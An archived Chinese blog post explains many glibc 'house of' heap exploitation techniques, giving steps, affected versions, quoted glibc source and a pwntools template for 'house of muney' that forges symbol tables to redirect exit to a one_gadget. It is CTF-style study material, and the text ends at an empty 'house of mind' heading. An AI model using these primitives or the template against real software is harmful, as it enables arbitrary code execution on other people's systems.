---
title: how2heap
author: s1nec-1o
blog_name: S1nec-1o's B1og
blog_url: https://s1nec-1o.github.io/
source_url: https://s1nec-1o.github.io/2025/02/21/how2heap
published_at: '2025-02-21'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- traditional pwn
summary: house of手法前言house of的手法只需理解其中的技巧，了解如何从小小的漏洞获得rce house of einherjar漏洞成因溢出写、off by one、off by null 适用范围 2.23—— 至今
  可分配大于处于 unsortedbin 的 chunk 利用原理利用 off by null...
license: 版权归原作者所有
content_hash: sha256:232dbef476b691d182b89f2549957d2f97a910a52b71da1dd3ff3ad6900ce196
---

> **原文标题**：how2heap
> **作者 / 博客**：s1nec-1o（[S1nec-1o's B1og](https://s1nec-1o.github.io/)）
> **原文链接**：<https://s1nec-1o.github.io/2025/02/21/how2heap>
> **发布日期**：2025-02-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# house of手法

## 前言

house of的手法只需理解其中的技巧，了解如何从小小的漏洞获得rce

## house of einherjar

### 漏洞成因

溢出写、`off by one`、`off by null`

### 适用范围

- `2.23`—— 至今
- 可分配大于处于 `unsortedbin` 的 `chunk`

### 利用原理

利用 `off by null` 修改掉 `chunk` 的 `size` 域的 `P` 位，绕过 `unlink` 检查，在堆的后向合并过程中构造出 `chunk overlapping`。

- 申请 `chunk A、chunk B、chunk C、chunk D`，`chunk D` 用来做 `gap`，`chunk A、chunk C` 都要处于 `unsortedbin` 范围
- 释放 `A`，进入 `unsortedbin`
- 对 `B` 写操作的时候存在 `off by null`，修改了 `C` 的 `P` 位
- 释放 `C` 的时候，堆后向合并，直接把 `A、B、C` 三块内存合并为了一个 `chunk`，并放到了 `unsortedbin` 里面
- 读写合并后的大 `chunk` 可以操作 `chunk B` 的内容，`chunk B` 的头

### 相关技巧

虽然该利用技巧至今仍可以利用，但是需要对 `unlink` 绕过的条件随着版本的增加有所变化。

最开始的 `unlink` 的代码是：

```cpp
/* Take a chunk off a bin list */
#define unlink(AV, P, BK, FD) {                                            \
    FD = P->fd;								      \
    BK = P->bk;								      \
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))		      \
      malloc_printerr (check_action, "corrupted double-linked list", P, AV);  \
    else {								      \
		// .....							      \
      }									      \
}
```

只需要绕过`__builtin_expect (FD->bk != P || BK->fd != P, 0)` 即可，因此，不需要伪造地址处于高位的 `chunk` 的 `presize` 域。

高版本的 `unlink` 的条件是：

```cpp
/* Take a chunk off a bin list.  */
static void
unlink_chunk (mstate av, mchunkptr p)
{
  if (chunksize (p) != prev_size (next_chunk (p)))  //new
    malloc_printerr ("corrupted size vs. prev_size");

  mchunkptr fd = p->fd;
  mchunkptr bk = p->bk;

  if (__builtin_expect (fd->bk != p || bk->fd != p, 0))
    malloc_printerr ("corrupted double-linked list");
	// ......
}
```

新增了 `chunksize (p) != prev_size (next_chunk (p))`，对 `chunksize` 有了检查，伪造的时候需要绕过。

### 利用效果

- 构造 `chunk overlap` 后，可以任意地址分配
- 结合其他方法进行任意地址读写

## House of muney

### 利用版本

- `2.23`—— 至今

这里分析函数延迟绑定机制中写入真实地址的过程

首先`push n;push m;jmp _dl_runtime_resolve_xsavec;`

> n是函数在.rela.plt的位置
>
> m是codebase

```
=> 0x7ffff7fd8d30 <_dl_runtime_resolve_xsavec>: endbr64
   0x7ffff7fd8d34 <_dl_runtime_resolve_xsavec+4>:       push   rbx
   0x7ffff7fd8d35 <_dl_runtime_resolve_xsavec+5>:       mov    rbx,rsp
   0x7ffff7fd8d38 <_dl_runtime_resolve_xsavec+8>:       and    rsp,0xffffffffffffffc0
   0x7ffff7fd8d3c <_dl_runtime_resolve_xsavec+12>:      sub    rsp,QWORD PTR [rip+0x23f4d]        # 0x7ffff7ffcc90 <_rtld_global_ro+432>
   0x7ffff7fd8d43 <_dl_runtime_resolve_xsavec+19>:      mov    QWORD PTR [rsp],rax
   0x7ffff7fd8d47 <_dl_runtime_resolve_xsavec+23>:      mov    QWORD PTR [rsp+0x8],rcx
   0x7ffff7fd8d4c <_dl_runtime_resolve_xsavec+28>:      mov    QWORD PTR [rsp+0x10],rdx
   0x7ffff7fd8d51 <_dl_runtime_resolve_xsavec+33>:      mov    QWORD PTR [rsp+0x18],rsi
   0x7ffff7fd8d56 <_dl_runtime_resolve_xsavec+38>:      mov    QWORD PTR [rsp+0x20],rdi
   0x7ffff7fd8d5b <_dl_runtime_resolve_xsavec+43>:      mov    QWORD PTR [rsp+0x28],r8
   0x7ffff7fd8d60 <_dl_runtime_resolve_xsavec+48>:      mov    QWORD PTR [rsp+0x30],r9
   0x7ffff7fd8d65 <_dl_runtime_resolve_xsavec+53>:      mov    eax,0xee
   0x7ffff7fd8d6a <_dl_runtime_resolve_xsavec+58>:      xor    edx,edx
   0x7ffff7fd8d6c <_dl_runtime_resolve_xsavec+60>:      mov    QWORD PTR [rsp+0x250],rdx
   0x7ffff7fd8d74 <_dl_runtime_resolve_xsavec+68>:      mov    QWORD PTR [rsp+0x258],rdx
   0x7ffff7fd8d7c <_dl_runtime_resolve_xsavec+76>:      mov    QWORD PTR [rsp+0x260],rdx
   0x7ffff7fd8d84 <_dl_runtime_resolve_xsavec+84>:      mov    QWORD PTR [rsp+0x268],rdx
   0x7ffff7fd8d8c <_dl_runtime_resolve_xsavec+92>:      mov    QWORD PTR [rsp+0x270],rdx
   0x7ffff7fd8d94 <_dl_runtime_resolve_xsavec+100>:     mov    QWORD PTR [rsp+0x278],rdx
   0x7ffff7fd8d9c <_dl_runtime_resolve_xsavec+108>:     xsavec [rsp+0x40]
   0x7ffff7fd8da1 <_dl_runtime_resolve_xsavec+113>:     mov    rsi,QWORD PTR [rbx+0x10]
   0x7ffff7fd8da5 <_dl_runtime_resolve_xsavec+117>:     mov    rdi,QWORD PTR [rbx+0x8]
   0x7ffff7fd8da9 <_dl_runtime_resolve_xsavec+121>:     call   0x7ffff7fd5e70 <_dl_fixup>
   0x7ffff7fd8dae <_dl_runtime_resolve_xsavec+126>:     mov    r11,rax
   0x7ffff7fd8db1 <_dl_runtime_resolve_xsavec+129>:     mov    eax,0xee
   0x7ffff7fd8db6 <_dl_runtime_resolve_xsavec+134>:     xor    edx,edx
   0x7ffff7fd8db8 <_dl_runtime_resolve_xsavec+136>:     xrstor [rsp+0x40]
   0x7ffff7fd8dbd <_dl_runtime_resolve_xsavec+141>:     mov    r9,QWORD PTR [rsp+0x30]
   0x7ffff7fd8dc2 <_dl_runtime_resolve_xsavec+146>:     mov    r8,QWORD PTR [rsp+0x28]
   0x7ffff7fd8dc7 <_dl_runtime_resolve_xsavec+151>:     mov    rdi,QWORD PTR [rsp+0x20]
   0x7ffff7fd8dcc <_dl_runtime_resolve_xsavec+156>:     mov    rsi,QWORD PTR [rsp+0x18]
   0x7ffff7fd8dd1 <_dl_runtime_resolve_xsavec+161>:     mov    rdx,QWORD PTR [rsp+0x10]
   0x7ffff7fd8dd6 <_dl_runtime_resolve_xsavec+166>:     mov    rcx,QWORD PTR [rsp+0x8]
   0x7ffff7fd8ddb <_dl_runtime_resolve_xsavec+171>:     mov    rax,QWORD PTR [rsp]
   0x7ffff7fd8ddf <_dl_runtime_resolve_xsavec+175>:     mov    rsp,rbx
   0x7ffff7fd8de2 <_dl_runtime_resolve_xsavec+178>:     mov    rbx,QWORD PTR [rsp]
   0x7ffff7fd8de6 <_dl_runtime_resolve_xsavec+182>:     add    rsp,0x18
   0x7ffff7fd8dea <_dl_runtime_resolve_xsavec+186>:     jmp    r11
```

保存工作状态，然后`jmp r11，即jmp _dl_fixup`

一下分析`_dl_fixup`

```cpp
/* This function is called through a special trampoline from the PLT the
   first time each PLT entry is called.  We must perform the relocation
   specified in the PLT of the given shared object, and return the resolved
   function address to the trampoline, which will restart the original call
   to that address.  Future calls will bounce directly from the PLT to the
   function.  */

DL_FIXUP_VALUE_TYPE
attribute_hidden __attribute ((noinline)) ARCH_FIXUP_ATTRIBUTE
_dl_fixup (
# ifdef ELF_MACHINE_RUNTIME_FIXUP_ARGS
	   ELF_MACHINE_RUNTIME_FIXUP_ARGS,
# endif
	   struct link_map *l, ElfW(Word) reloc_arg)
{
  // 这里的l是二进制程序本身的link_map，而不是so的
  // 第一个参数是上面的m，即codebase，第二个参数是上述的n，即.rela.plt的偏移

  // 首先根据link_map中记录的信息，找到动态链接相关的符号表和字符串表
  const ElfW(Sym) *const symtab
    = (const void *) D_PTR (l, l_info[DT_SYMTAB]);
  const char *strtab = (const void *) D_PTR (l, l_info[DT_STRTAB]);

  // 找到对应的重定位元素、符号表、字符串
  const PLTREL *const reloc
    = (const void *) (D_PTR (l, l_info[DT_JMPREL]) + reloc_offset);
  const ElfW(Sym) *sym = &symtab[ELFW(R_SYM) (reloc->r_info)];
  const ElfW(Sym) *refsym = sym;
  // rel_addr 即为got表的地址，在查找到符号真实地址之后会回填到这个地址中
  void *const rel_addr = (void *)(l->l_addr + reloc->r_offset);
  lookup_t result;
  DL_FIXUP_VALUE_TYPE value;

  /* Sanity check that we're really looking at a PLT relocation.  */
  assert (ELFW(R_TYPE)(reloc->r_info) == ELF_MACHINE_JMP_SLOT);

   /* Look up the target symbol.  If the normal lookup rules are not
      used don't look in the global scope.  */
  if (__builtin_expect (ELFW(ST_VISIBILITY) (sym->st_other), 0) == 0)
    {
      const struct r_found_version *version = NULL;

      if (l->l_info[VERSYMIDX (DT_VERSYM)] != NULL)
	{
	  const ElfW(Half) *vernum =
	    (const void *) D_PTR (l, l_info[VERSYMIDX (DT_VERSYM)]);
	  ElfW(Half) ndx = vernum[ELFW(R_SYM) (reloc->r_info)] & 0x7fff;
	  version = &l->l_versions[ndx];
	  if (version->hash == 0)
	    version = NULL;
	}

      /* We need to keep the scope around so do some locking.  This is
	 not necessary for objects which cannot be unloaded or when
	 we are not using any threads (yet).  */
      int flags = DL_LOOKUP_ADD_DEPENDENCY;
      if (!RTLD_SINGLE_THREAD_P)
	{
	  THREAD_GSCOPE_SET_FLAG ();
	  flags |= DL_LOOKUP_GSCOPE_LOCK;
	}

#ifdef RTLD_ENABLE_FOREIGN_CALL
      RTLD_ENABLE_FOREIGN_CALL;
#endif
	// 第一个参数是字符串地址，根据符号表和字符串表得到的
	// 第二个参数是link_map
	// 第三个参数是符号表的地址，是一个栈地址，最后会修正得到的符号表
	// 第四个参数是scope，表示查找的范围
	// 第五个参数是版本信息
	// 后面的参数都是固定的
      result = _dl_lookup_symbol_x (strtab + sym->st_name, l, &sym, l->l_scope,
				    version, ELF_RTYPE_CLASS_PLT, flags, NULL);

      /* We are done with the global scope.  */
      if (!RTLD_SINGLE_THREAD_P)
	THREAD_GSCOPE_RESET_FLAG ();

#ifdef RTLD_FINALIZE_FOREIGN_CALL
      RTLD_FINALIZE_FOREIGN_CALL;
#endif

      /* Currently result contains the base load address (or link map)
	 of the object that defines sym.  Now add in the symbol
	 offset.  */
      value = DL_FIXUP_MAKE_VALUE (result,
				   SYMBOL_ADDRESS (result, sym, false));
    }
  else
    {
      /* We already found the symbol.  The module (and therefore its load
	 address) is also known.  */
      value = DL_FIXUP_MAKE_VALUE (l, SYMBOL_ADDRESS (l, sym, true));
      result = l;
    }

  /* And now perhaps the relocation addend.  */
  value = elf_machine_plt_value (l, reloc, value);

  if (sym != NULL
      && __builtin_expect (ELFW(ST_TYPE) (sym->st_info) == STT_GNU_IFUNC, 0))
    value = elf_ifunc_invoke (DL_FIXUP_VALUE_ADDR (value));

  /* Finally, fix up the plt itself.  */
  if (__glibc_unlikely (GLRO(dl_bind_not)))
    return value;
	// 修正got表条目
  return elf_machine_fixup_plt (l, result, refsym, sym, reloc, rel_addr, value);
}
```

只了解了大概流程

### 利用过程

`ptmalloc` 堆分配器在分配超大内存 `> 128K` 的时候，会调用 `mmap` 申请系统内存，此时申请到的内存一般位于 `libc.so.6` 映射的内存地址的低地址处。`house of muney` 的核心在于修改 `mmap` 内存的 `size` 大小，使其能把 `libc.so.6` 的符号表、哈希表等数据所在的地址空间也释放掉。然后再把这一片空间给申请回来，就能伪造符号表、哈希表，那么在解析函数实际地址的时候就能控制其解析为任意地址，进而控制程序执行流。

1. `A = mmap(addr=NULL, length=0x1000,...)`
2. 修改 `A` 的 `size`，为 `0x1000 + XXX`
3. `free(A)`，实际执行的是：`munmap(A, 0x1000 + XXX)`，就可以偷取 `glibc` 的内存
4. `mmap(addr=NULL, length=0x1000 + XXX, ... )`，然后输入数据，就可以控制 “偷去” 的内存的内容
5. 在进行符号解析的时候，进行任意函数调用

需要伪造的结构有：

1. **bitmask_word**
2. **bucket**
3. **hasharr**，需要多伪造几个，并不是第一个就满足条件
4. **target symbol ->st_value**，符号表中，除了st_value修改为目标地址外，其他成员建议保持不变

简单来说，就是伪造符号表，让初次调用funcA时的真实地址，解析成funcB达到任意代码执行的效果

给出模板

```python
add(0, 0x40000 - 0x2000)
dbg()
edit(0, -8, p64(0x41002 + 0x5000 + 0x4000))  #修改size，以让mmap可以申请到libc段上的空间（malloc过大的chunk会重新申请一个段来存储chunk，该段与libc接近）
free(0)
add(0, 0x41000 * 2 + 0x4000)

# Step 2: Prepare offsets and gadgets
base_off = 0x7dff0                           #mmap段与libc_base的差值
one_gadget = [0xe3afe, 0xe3b01, 0xe3b04][1]

gnu_hash_section = libc.get_section_by_name('.gnu.hash')
dynsym_section = libc.get_section_by_name('.dynsym')
dynstr_section = libc.get_section_by_name('.dynstr')

# Step 3: Calculate hash and offsets
namehash = gnu_hash_section.gnu_hash('exit')
bloom_off = gnu_hash_section['sh_addr'] + 4 * gnu_hash_section._wordsize
bucket_off = bloom_off + gnu_hash_section.params['bloom_size'] * gnu_hash_section._xwordsize

bloom_elem_idx = int(namehash / gnu_hash_section.elffile.elfclass) % gnu_hash_section.params['bloom_size']
bloom_elem_off = bloom_off + bloom_elem_idx * gnu_hash_section._xwordsize
bloom_elem_val = gnu_hash_section.params['bloom'][bloom_elem_idx]

bucket_elem_idx = namehash % gnu_hash_section.params['nbuckets']
bucket_elem_off = bucket_off + bucket_elem_idx * gnu_hash_section._wordsize
bucket_elem_val = gnu_hash_section.params['buckets'][bucket_elem_idx]

hasharr_off = gnu_hash_section._chain_pos + (bucket_elem_val - gnu_hash_section.params['symoffset']) * gnu_hash_section._wordsize
sym_off = dynsym_section['sh_offset'] + bucket_elem_val * dynsym_section['sh_entsize']

# Step 4: Prepare the new symbol entry for `exit`
sym_value = b''
sym_value += p32(libc.search(b'exit\x00').__next__() - dynstr_section['sh_offset'])  # st_name
sym_value += p8(0x12)  # st_info
sym_value += p8(0)  # st_other
sym_value += p16(1)  # st_shndx
sym_value += p64(one_gadget)  # st_value  #目标地址----------------------
sym_value += p64(8)  # st_size

# Step 5: Edit the heap to overwrite the hash table and symbol table
edit(0, base_off + bloom_elem_off, p64(bloom_elem_val))
edit(0, base_off + bucket_elem_off, p32(bucket_elem_val))
edit(0, base_off + hasharr_off, p32(namehash))
edit(0, base_off + sym_off, sym_value)
dbg()
# Step 6: Trigger the exploit
io.sendlineafter(b"option:", b"5")   #首次调用exit函数
io.interactive()
```

## house of spirit

### 漏洞成因

堆溢出写

### 适用范围

- `2.23`—— 至今

### 利用原理

利用堆溢出，修改 `chunk size`，伪造出 `fake chunk`，然后通过堆的释放和排布，控制 `fake chunk`。`house of spirit` 的操作思路有很多，比如可以按如下操作进行利用：

- 申请 `chunk A、chunk B、chunk C、chunk D`
- 对 `A` 写操作的时候溢出，修改 `B` 的 `size` 域，使其能包括 `chunk C`
- 释放 `B`，然后把 `B` 申请回来，再释放 `C`，则可以通过读写 `B` 来控制 `C` 的内容

### 相关技巧

起初 `house of spirit` 主要是针对 `fastbin`，后来引入了 `tcachebin` 后，也可以使用 `tcachebin` 版本的 `house of spirit`。利用方法与 `fastbin` 场景下类似，注意好不同版本下的检查条件即可。

### 利用效果

- 劫持 `fastbin/tcachebin` 的 `fd` 之后，可以任意地址分配、任意地址读写

## house of force

### 漏洞成因

堆溢出写 `top_chunk`

### 适用范围

- `2.23`——`2.28`
- 可分配任意大小的 `chunk`
- 需要泄露或已知地址

### 利用原理

对 `top_chunk` 的利用，过程如下：

- 申请 `chunk A`
- 写 `A` 的时候溢出，修改 `top_chunk` 的 `size` 为很大的数
- 分配很大的 `chunk` 到任意已知地址

### 相关技巧

注意，在 `glibc-2.29` 后加入了检测，`house of force` 基本失效：

![image-20250217172739313](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250217172739313.png)

### 利用效果

- 任意地址分配
- 任意地址读写

## house of lore

### 漏洞成因

堆溢出、`use after free`、`edit after free`

### 适用范围

- `2.23`—— 至今
- 需要泄露或已知地址

### 利用原理

控制 `smallbin` 的 `bk` 指针，示例如下：

- 申请 `chunk A、chunk B、chunk C`，其中 `chunk B` 大小位于 `smallbin`
- 释放 `B`，申请更大的 `chunk D`，使得 `B` 进入 `smallbin`
- 写 `A`，溢出修改 `B` 的 `bk`，指向地址 `X`，这里有 `fake chunk`
- 布置 `X->fd == &B`
- 分配两次后即可取出位于 `X` 地址处的 `fake chunk`

### 相关技巧

在引入了 `tcache stash unlink` 的时候，需要注意绕过：

```cpp
#if USE_TCACHE
	  /* While we're here, if we see other chunks of the same size,
	     stash them in the tcache.  */
	  size_t tc_idx = csize2tidx (nb);
	  if (tcache && tc_idx < mp_.tcache_bins)
	    {
	      mchunkptr tc_victim;

	      /* While bin not empty and tcache not full, copy chunks over.  */
	      while (tcache->counts[tc_idx] < mp_.tcache_count
		     && (tc_victim = last (bin)) != bin)
		{
		  if (tc_victim != 0)
		    {
		      bck = tc_victim->bk;
		      set_inuse_bit_at_offset (tc_victim, nb);
		      if (av != &main_arena)
			set_non_main_arena (tc_victim);
		      bin->bk = bck;
		      bck->fd = bin;

		      tcache_put (tc_victim, tc_idx);
	            }
		}
	    }
#endif
```

要么使其满足 `tc_victim = last (bin)) == bin`、要么使其满足：`tcache->counts[tc_idx] ≥ mp_.tcache_count`。否则可能会因为非法内存访问使得程序 `down` 掉。(**对应tcache为空或者满**)

实际上，这个技巧用得不是很多，因为在同等条件下，更偏向于利用 `fastbin/tcachebin`。

### 利用效果

- 任意地址分配
- 任意地址读写

## house of orange

### 漏洞成因

堆溢出写

### 适用范围

- `2.23`——`2.26`
- **没有 `free`**
- 可以 `unsortedbin attack`

### 利用原理

`house of orange` 可以说是开启了堆与 `IO` 组合利用的先河，是非常经典、漂亮、精彩的利用组合技。利用过程还要结合 `top_chunk` 的性质，利用过程如下：

**stage1**

- 申请 `chunk A`，假设此时的 `top_chunk` 的 `size` 为 `0xWXYZ`
- 写 `A`，溢出修改 `top_chunk` 的 `size` 为 `0xXYZ`（需要满足页对齐的检测条件）
- 申请一个大于 `0xXYZ` 大小的 `chunk`，此时 `top_chunk` 会进行 `grow`，并将原来的 `old top_chunk` 释放进入 `unsortedbin`

**stage2**

- 溢出写 `A`，修改处于 `unsortedbin` 中的 `old top_chunk`，修改其 `size` 为 `0x61`，其 `bk` 为 `&_IO_list_all-0x10`，同时伪造好 `IO_FILE` 结构
- 申请非 `0x60` 大小的 `chunk` 的时候，首先触发 `unsortedbin attack`，将`_IO_list_all` 修改为 `main_arena+88`，然后 `unsortedbin chunk` 会进入到 `smallbin`，大小为 `0x60`；接着遍历 `unsortedbin` 的时候触发了 `malloc_printerr`，然后调用链为： `malloc_printerr -> libc_message -> abort -> _IO_flush_all_lockp`，调用到伪造的 `vtable` 里面的函数指针（也可以exit调用之类的，感觉不一定局限于`malloc_printerr`）

### 相关技巧

- 在 `glibc-2.24` 后加入了 `vtable` 的 `check`，不能任意地址伪造 `vatble` 了，但是可以利用 `IO_str_jumps` 结构进行利用。
- 在 `glibc-2.26` 后，`malloc_printerr` 不再刷新 `IO` 流了，所以该方法失效
- 由于`_mode` 的正负性是随机的，影响判断条件，大概有 `1/2` 的概率会利用失败，多试几次就好

### 利用效果

- 任意函数执行
- 任意命令执行

## house of rabbit

### 漏洞成因

堆溢出写、`use after free`、`edit after free`

### 适用范围

- `2.23`——`2.26`
- 超过 `0x400` 大小的堆分配
- 可以写 `fastbin` 的 `fd` 或者 `size` 域

### 利用原理

该利用技巧的核心是 `malloc_consolidate` 函数，当检测到有 `fastbin` 的时候，会取出每一个 `fastbin chunk`，将其放置到 `unsortedbin` 中，并进行合并。以修改 `fd` 为例，利用过程如下：

- 申请 `chunk A`、`chunk B`，其中 `chunk A` 的大小位于 `fastbin` 范围
- 释放 `chunk A`，使其进入到 `fastbin`
- 利用 `use after free`，修改 `A->fd` 指向地址 `X`，需要伪造好 `fake chunk`，使其不执行 `unlink` 或者绕过 `unlink`
- 分配足够大的 `chunk`，或者释放 `0x10000` 以上的 `chunk`，只要能触发 `malloc_consolidate` 即可
- 此时 `fake chunk` 被放到了 `unsortedbin`，或者进入到对应的 `smallbin/largebin`
- 取出 `fake chunk` 进行读写即可

### 相关技巧

- `2.26` 加入了 `unlink` 对 `presize` 的检查
- `2.27` 加入了 `fastbin` 的检查

抓住重点：`house of rabbit` 是对 `malloc_consolidate` 的利用。因此，不一定要按照原作者的思路来，他的思路需要满足的条件太多了。

### 利用效果

- 任意地址分配
- 任意地址读写

## house of roman

### 漏洞成因

`use after free`、堆溢出

### 适用范围

- `2.23`——`2.29`
- 可以 `use after edit`
- 不需要泄露地址
- 需要部分字节

### 利用原理

- 申请chunkA，chunkB，chunkC，chunkD，chunkE，其中chunkB的大小为0xd0
- 在chunkB中写入`"A"*0x68+p64(0x61)`
- 释放掉B，B进入unsortedbin，然后chunkA溢出修改chunkB的size为0x71，此时chunkB的fd和bk都是main_arena+88
- 然后将chunkD和chunkE都释放进fastbin中，size域为0x70的
- 然后利用uaf部分地址写，将chunkB伪造的chunk链入fastbin中

  ```d
  0x70: 0x555555757160 —▸ 0x555555757020 —▸ 0x7ffff7dd1b78 (main_arena+88) ◂— 0x7ffff7dd1b78
  ```
- 然后修改chunkB的fd的低2字节，使B->fd= malloc_hook - 0x23
- 然后分配3个chunk的size为0x70的就能获得这个fake chunk了
- 然后在之前就要多分配一个0x70大小的chunk此时来通过uaf修复fastbin（注意堆风水）
- 之后通过unsortedbin attack来修改malloc_hook为一个libcbase+0xXXXX
- 之后部分写malloc_hook的低字节使其偏向onegadget，需要爆破

### 相关技巧

- 使用 `house of roman` 的时候，需要采用多线程爆破
- 可以使用其他方法代替，比如先攻击 `stdout` 泄露地址，使得爆破的成本降低

### 利用效果

- 执行 `one_gadget`
- 绕过 `ASLR`

## house of storm

### 漏洞成因

堆溢出、`use after free`、`edit after free`

### 适用范围

- `2.23`——`2.28` 因为2.29的unsortedbin attack失效
- 可以进行 `unsortedbin attack`
- 可以进行 `largebin attack`，修改 `bk` 和 `bk_nextsize`
- 可以分配 `0x50` 大小的 `chunk`

### 利用原理

`house of storm` 也是一款组合技，利用开启了 `PIE` 的 `x64` 程序的堆地址总是 `0x55xxxx...` 或者 `0x56xxxx...` 开头这一特性，使用一次 `largebin attack` 写两个堆地址，使用一次 `unsortedbin attack` 写一次 `libc` 地址，可以实现任意地址分配。虽然 `house of storm` 最后能达到任意地址分配，但是由于其所需的条件比较多，一般可以用其他更简便的堆利用技术代替。利用思路如下：

- 进行一次 `unsortedbin attack`，其 `bk` 修改为 `addr`
- 进行一次 `largebin attack`，其 `bk` 修改为 `addr+0x10`，`bk_nextsize` 修改为 `addr-0x20+3`
- 申请 `0x50` 大小的 `chunk` 即可申请到 `addr` 处

### 相关技巧

需要注意的有：

- 该方法成功的几率是 `50%`，因为 `0x55` 会触发 `assert` 断言，`0x56` 才能成功
- 申请 `addr` 处的 `chunk` 的时候需要从 `unsortedbin` 里面取

### 利用效果

- 任意地址分配

## house of corrosion

### 漏洞成因

堆溢出、`use after free`

### 适用范围

- `2.23`—— 至今
- 任意大小分配
- 可以修改 `global_max_fast`
- 不需要泄露地址

### 利用原理

一个非常 `tricky` 的方法，可以绕过 `aslr`，不需要泄露地址都能达成 `rce`，可以很很多方法结合起来应用。先说利用原理：

- 使用 `unsortedbin attack/largebin attack` 等方法，成功修改 `global_max_fast` 的值为很大的值。如果使用 `unsortedbin attack`，不需要泄露地址，爆破 `1/16` 即可
- 申请任意大小的 `chunk`，这些 `chunk` 都会被视为 `fastbin chunk`，然后利用这些 `chunk` 来进行读和写

此时的计算公式为：

```cpp
chunk size = (chunk addr - &main_arena.fastbinsY) x 2 + 0x20
```

**原语1：**（任意地址任意写）

- 假如我们要修改的地址为0x2000上的数据，此时我们的main_arena.fatbinsY的地址是0x1000
- 计算size=(0x2000-0x1000)*2+0x20=0x2020，所以就要先事先chunkA=malloc(0x2018)
- 之后通过unsortedbin attack或者largebin attack，改写global_max_fast
- 此时free掉事先分配好的chunkA，目标地址会指向A

  ![image-20250218153144362](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218153144362.png)
- 通过UAF修改A的fd为value，*A=value

  ![image-20250218153228419](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218153228419.png)
- 之后再分配回来，value也就成功写入对应的target_addr

  ![image-20250218153328675](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218153328675.png)

**原语2：**（转移已经存在的值）

- 首先假设目标地址为0x2000，0x3000上存有一个libc地址，fastbinY的地址为0x1000，计算`size1=(0x2000-0x1000)*2+0x20=0x2020`，`size2=(0x3000-0x1000)*2+0x20=0x4020`
- 此时分配两个size都为size1的chunkA和chunkB，并且通过unsortedbin attack或者largebin attack改写global_max_fast
- 之后释放掉chunkA和chunkB

  ![image-20250218154308999](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218154308999.png)
- 通过UAF，部分写chunkA的fd使其指向本身，达到double free类似的效果

  ![image-20250218154357013](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218154357013.png)
- 再把A给分配回来，同时篡改chunkA的size为size2，释放掉A

  ![image-20250218154440828](C:/Users/Lenovo/AppData/Roaming/Typora/typora-user-images/image-20250218154440828.png)
- 再次篡改A的size,恢复为size1，然后malloc(size1),就成功完成src->dst数据的转移

### 相关技巧

- 虽然至今都能使用 `house of corrosion`，但是在 `glibc-2.37` 版本中，`global_max_fast` 的数据类型被修改为了 `int8_u`，进而导致可控的空间范围大幅度缩小。
- `house of corrosion` 也可以拓展到 `tcachebin` 上
- 适当控制 `global_max_fast` 的大小，把握控制的空间范围
- 可以和 `IO_FILE` 结合起来泄露信息

### 利用效果

- `glibc` 上的地址泄露
- 执行 `one_gadget`

## house of husk

### 漏洞成因

堆溢出

### 适用范围

- 2.23–2.35
- 劫持 `__printf_function_table` 使其不为空，劫持 `__printf_arginfo_table` 使其表中存放的 `spec` 的位置是 `backdoor()`，执行到 `printf` 函数时就可以将执行流劫持到 `backdoor()`
- 可触发格式化字符串解析

> 简单来说printf对自定义的格式化字符串的处理优先于默认的格式化字符串处理，我们通过篡改`__printf_function_table`来使程序认为存在注册过的自定义格式化字符串，从而触发`__printf_arginfo_table`上的函数指针

### 利用原理

调用处 `1`：

```cpp
//
  /* Use the slow path in case any printf handler is registered.  */
  if (__glibc_unlikely (__printf_function_table != NULL
			|| __printf_modifier_table != NULL
			|| __printf_va_arg_table != NULL))
    goto do_positional;

// vfprintf-internal.c#1763
nargs += __parse_one_specmb (f, nargs, &specs[nspecs], &max_ref_arg);

// printf-parsemb.c (__parse_one_specmb函数)
/* Get the format specification.  */
spec->info.spec = (wchar_t) *format++;
spec->size = -1;
if (__builtin_expect (__printf_function_table == NULL, 1) // 判断是否为空
  || spec->info.spec > UCHAR_MAX
  || __printf_arginfo_table[spec->info.spec] == NULL // 判断是否为空
  /* We don't try to get the types for all arguments if the format
 uses more than one.  The normal case is covered though.  If
 the call returns -1 we continue with the normal specifiers.  */
  || (int) (spec->ndata_args = (*__printf_arginfo_table[spec->info.spec]) // 调用__printf_arginfo_table中的函数指针
               (&spec->info, 1, &spec->data_arg_type,
                &spec->size)) < 0)
{
    // ......
}
```

利用方式为：

- `__printf_function_table` 和`__printf_arginfo_table` 分别写为 `chunk A` 和 `chunk B` 的地址
- 设占位符为 `α`，此时 `chunk B` 的内容应该为 `p64(0) x ord(α-2) + p64(one_gadget)`

调用处 `2`：

```cpp
// vfprintf-internal.c#1962
if (spec <= UCHAR_MAX
          && __printf_function_table != NULL
          && __printf_function_table[(size_t) spec] != NULL)
{
	// ......

      /* Call the function.  */
      function_done = __printf_function_table[(size_t) spec](s, &specs[nspecs_done].info, ptr); // 调用__printf_function_table中的函数指针

    if (function_done != -2)
    {
      /* If an error occurred we don't have information
         about # of chars.  */
      if (function_done < 0)
        {
          /* Function has set errno.  */
          done = -1;
          goto all_done;
        }

      done_add (function_done);
      break;
    }
}
```

利用方式为：

- `__printf_function_table` 和`__printf_arginfo_table` 分别写为 `chunk A` 和 `chunk B` 的地址
- 设占位符为 `α`，此时 `chunk A` 的内容应该为 `p64(0) x ord(α-2) + p64(one_gadget)`

该处调用在高版本被删除。

### 相关技巧

- 该技巧一般和 `largebin attack` 结合起来
- 在低于 `2.36` 版本中，`__malloc_assert` 中有格式化字符串的解析
- 还有一个`__printf_va_arg_table` 也是可以利用的，但是条件比较苛刻

### 利用效果

- 执行 `one_gadget`
- 执行 `rop` 控制程序执行流

## house of kauri

### 漏洞成因

堆溢出

### 适用范围

- `2.26`——`2.32`

### 利用原理

利用原理很简单，修改 `tcachebin` 的 `size`，然后使其被放到不同大小的 `tcachebin` 链表里面去。我感觉这个技巧是很基础的 `tcachebin` 技巧，甚至不应该被称之为 `house of`。

### 相关技巧

- 无

### 利用效果

- 多个 `tcachebin` 链表中存放同一个 `chunk`

## house of mind

### 漏洞成因

堆溢出，`edit after free`

